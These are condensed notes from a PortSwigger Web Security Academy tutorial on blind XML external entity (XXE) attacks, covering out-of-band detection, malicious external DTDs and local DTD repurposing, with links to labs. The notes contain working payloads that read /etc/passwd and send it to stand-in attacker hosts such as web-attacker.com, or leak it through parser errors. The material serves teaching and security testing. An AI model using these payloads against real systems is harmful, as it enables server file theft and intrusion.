# PortSwigger Web Security Academy - Finding and exploiting blind XXE
Source: https://portswigger.net/web-security/xxe/blind
Scraped: 2026-11-29

## What blind XXE is
App is vulnerable but does not return defined external entity values in responses. Direct file retrieval impossible. Two broad exploitation paths:
- Trigger out-of-band network interactions, sometimes exfiltrating data in the interaction.
- Trigger XML parsing errors whose error messages contain sensitive data.

## Detecting blind XXE via OOB (OAST)
Same as XXE-SSRF but point the entity at a system you control:
```
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "http://f2g9j7hhkax.web-attacker.com"> ]>
```
Use the entity in a data value. Server makes a back-end HTTP request; monitor for the DNS lookup + HTTP request.

### Parameter entities
When regular entities are blocked (input validation / parser hardening), use XML parameter entities. Declared with `%` before the name, referenced with `%` instead of `&`:
```
<!ENTITY % myparameterentity "my parameter entity value" >
%myparameterentity;
```
OOB detection via parameter entity:
```
<!DOCTYPE foo [ <!ENTITY % xxe SYSTEM "http://f2g9j7hhkax.web-attacker.com"> %xxe; ]>
```
Parameter entities can only be referenced within the DTD.

## Exfiltrate data out-of-band
Host a malicious DTD on your server, invoke it from the in-band payload.
Malicious DTD (malicious.dtd):
```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfiltrate SYSTEM 'http://web-attacker.com/?x=%file;'>">
%eval;
%exfiltrate;
```
Steps: `%file` = contents of /etc/passwd; `%eval` dynamically declares `%exfiltrate` whose value makes an HTTP request containing `%file` in the query string; `%eval;` performs the dynamic declaration; `%exfiltrate;` fires the request.
In-band payload submitted to the app:
```
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://web-attacker.com/malicious.dtd"> %xxe;]>
```
Parser fetches the external DTD and interprets it inline -> /etc/passwd sent to attacker.

NOTE: may fail on content with newlines (/etc/passwd) because some parsers validate URL characters via an API. Use FTP protocol instead of HTTP, or target a newline-free file like /etc/hostname.

LAB (PRACTITIONER): Exploiting blind XXE to exfiltrate data using a malicious external DTD.

## Retrieve data via error messages
Trigger an XML parse error whose message contains the data; effective if the app returns the error. Malicious external DTD:
```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; error SYSTEM 'file:///nonexistent/%file;'>">
%eval;
%error;
```
`%error` loads a nonexistent file whose name contains `%file` -> error like:
```
java.io.FileNotFoundException: /nonexistent/root:x:0:0:root:/root:/bin/bash ...
```
LAB (PRACTITIONER): Exploiting blind XXE to retrieve data via error messages.

## Repurposing a local DTD (error-based, no OOB)
The error technique above uses a parameter entity inside another parameter entity's definition - per spec, allowed in EXTERNAL DTDs but not INTERNAL DTDs (many parsers reject it).

Loophole: if a document's DTD is a hybrid of internal + external declarations, the internal DTD can redefine entities declared in the external DTD; then the restriction is relaxed. So invoke a DTD file that already exists on the local filesystem and redefine one of its entities to trigger an error leaking data. (Technique pioneered by Arseniy Sharoglazov, #7 in top-10 web hacking techniques of 2018.)

Example: /usr/local/app/schema.dtd defines entity `custom_entity`. Hybrid payload:
```
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/local/app/schema.dtd">
<!ENTITY % custom_entity '
<!ENTITY &#x25; file SYSTEM "file:///etc/passwd">
<!ENTITY &#x25; eval "<!ENTITY &#x26;#x25; error SYSTEM &#x27;file:///nonexistent/&#x25;file;&#x27;>">
&#x25;eval;
&#x25;error;
'>
%local_dtd;
]>
```
Defines `%local_dtd` = contents of the local external DTD; redefines `custom_entity` to contain the error-based exploit; uses `%local_dtd;` so the external DTD is interpreted with the redefined entity.

### Locating a local DTD to repurpose
App returns parser errors, so enumerate local DTDs by trying to load them:
```
<!DOCTYPE foo [
<!ENTITY % local_dtd SYSTEM "file:///usr/share/yelp/dtd/docbookx.dtd">
%local_dtd;
]>
```
(Missing file -> error.) GNOME systems often have /usr/share/yelp/dtd/docbookx.dtd. After finding a present file, obtain a copy (usually open source), find an entity to redefine.

LAB (EXPERT): Exploiting XXE to retrieve data by repurposing a local DTD.
